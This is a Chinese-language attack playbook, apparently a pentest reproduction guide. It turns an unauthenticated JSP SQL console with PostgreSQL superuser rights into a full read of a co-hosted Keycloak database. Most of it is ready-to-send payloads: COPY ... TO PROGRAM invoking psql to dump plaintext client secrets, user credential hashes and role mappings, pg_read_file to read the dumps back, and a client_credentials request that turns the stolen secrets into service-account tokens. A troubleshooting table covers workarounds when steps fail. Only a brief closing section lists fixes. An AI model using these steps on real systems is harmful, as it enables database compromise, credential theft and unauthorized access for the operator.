# 无鉴权 JSP SQL 控制台 → 跨库读 Keycloak：client secret 明文集与全部凭据表

## 前置条件
- 应用侧存在部署遗留的 SQL 查询 JSP（无鉴权，POST 参数一般叫 `q`）
- 该 JSP 的 JDBC 账号是 PostgreSQL superuser（能 `COPY ... TO PROGRAM` / `pg_read_file`）
- Keycloak 与业务库在**同一个 PostgreSQL 实例**的不同 database 里
- 一个能确认「页面活着」的回显，典型是 `CONNECTED USER=<user> DB=<db>`

## 复现步骤

### 0) 判活 / 判权
```
POST /<APP_CTX>/<name>.jsp
Content-Type: application/x-www-form-urlencoded

q=SELECT current_user,current_database(),version();
```
判据：`HTTP 200` + `CONNECTED USER=... DB=...` + 查询结果行。
```
q=SELECT rolname,rolsuper FROM pg_roles WHERE rolname=current_user;
```
判据：`rolsuper = t`（否则后续 PROGRAM 路径不通）。

### 1) 列出同实例所有库
```
q=SELECT datname FROM pg_database WHERE datistemplate=false ORDER BY 1;
```
判据：结果中出现 `keycloak`（常与业务库、`postgres`、旧库并列）。

### 2) 跨库导出 client 表
dba 在业务库里没有 keycloak 库的跨库读权，所以在**库主机上**借 `COPY ... TO PROGRAM` 调 psql 落盘：
```
q=COPY (SELECT '') TO PROGRAM 'PGPASSWORD=<DB_PASS> psql -h 127.0.0.1 -U dba -d keycloak -At -c "select realm_id,client_id,enabled,public_client,service_accounts_enabled,secret from public.client order by 1,2" > /tmp/zz_kc.txt 2>&1';
```
`<DB_PASS>` 取自 JSP 源码里硬编码的 JDBC 串（`jdbc:postgresql://<DB_IP>:5432/<db>, <user>/<pass>`）。
判据：`200` 且回显 `UPDATED=0`。

### 3) 回读
```
q=SELECT pg_read_file('zz_kc.txt');
```
判据输出形如：
```
1fa5b2c6-...|alprestamo|t
1fa5b2c6-...|cliente|t|f|t|<CLIENT_SECRET>
cb615c0d-...|master|t
```
列序为 `realm_id|client_id|enabled|public_client|service_accounts_enabled|secret`；
倒数第二列 `t` = 该客户端开启了 service account ⇒ secret 可直接换令牌。

顺手把用户、版本、凭据一起取走（同样两步落盘+回读）：
```
q=COPY (SELECT '') TO PROGRAM 'PGPASSWORD=<DB_PASS> psql -h 127.0.0.1 -U dba -d keycloak -At -c "select id,username,service_account_client_link from public.user_entity; select * from public.migration_model; select * from public.credential; select * from public.user_role_mapping" > /tmp/zz_kc2.txt 2>&1';
q=SELECT pg_read_file('zz_kc2.txt');
```
`migration_model` 的 `nb2y5|19.0.1` 这类行用于确定 Keycloak 精确版本，对齐该版本的表结构与凭据哈希格式。

### 4) 换令牌（Keycloak HTTP 入口可用时）
```
POST /realms/<REALM>/protocol/openid-connect/token
Content-Type: application/x-www-form-urlencoded

grant_type=client_credentials&client_id=<CLIENT_ID>&client_secret=<CLIENT_SECRET>
```
判据：`200` + `access_token`，JWT payload 中 `azp=<CLIENT_ID>`、`preferred_username=service-account-<CLIENT_ID>`。
错误码解读：`invalid_client` = secret 已轮换/客户端不存在；`unauthorized_client` = 服务账号未启用。
入口常见位置：`/realms/...`、`/auth/realms/...`、`/<ctx>/realms/...`，以及内网 8080/8443。

## 判据本质
未鉴权的 SQL 执行面 + superuser 权限 = 整个 PG 实例任意库的离线读。Keycloak 把 client secret 以**明文列**存 `public.client.secret`，没有额外加密层，所以拿到库即等于拿到全部 OIDC 客户端凭据。

## 常见失败原因
| 现象 | 原因 / 处置 |
|---|---|
| POST 后无回显 | 参数名不是 `q`；看页面源码或改 `sql`/`query` 试 |
| `COPY ... TO PROGRAM` permission denied | 不是 superuser；退而用 `pg_read_file` 读已知路径 |
| `psql: command not found` | 库主机无客户端；改用 `pg_read_file` 直读数据目录文件，或 dblink/外部表 |
| `could not open file` | 目标目录不可写；换 `/tmp` 或 `C:\Windows\Temp` |
| secret 列全空 | 该 client 是 public client（`public_client=t`），换下一条 |
| Keycloak 入口 404 | 换 `/auth` 前缀、上下文路径、内网端口；入口缺失不影响「库已离线被读」的结论 |

## 影响
- 全量 Keycloak 库离线可读：用户、`credential` 哈希、离线会话、全部 client 密钥、角色映射
- 开启 service account 的机密客户端可被用来获取 realm 级服务账号令牌（`access_token` 无人工交互、可长期复用）
- 修复：删掉遗留 JSP、JDBC 账号降权（禁止 superuser）、Keycloak 独立实例与独立凭据、定期轮换 client secret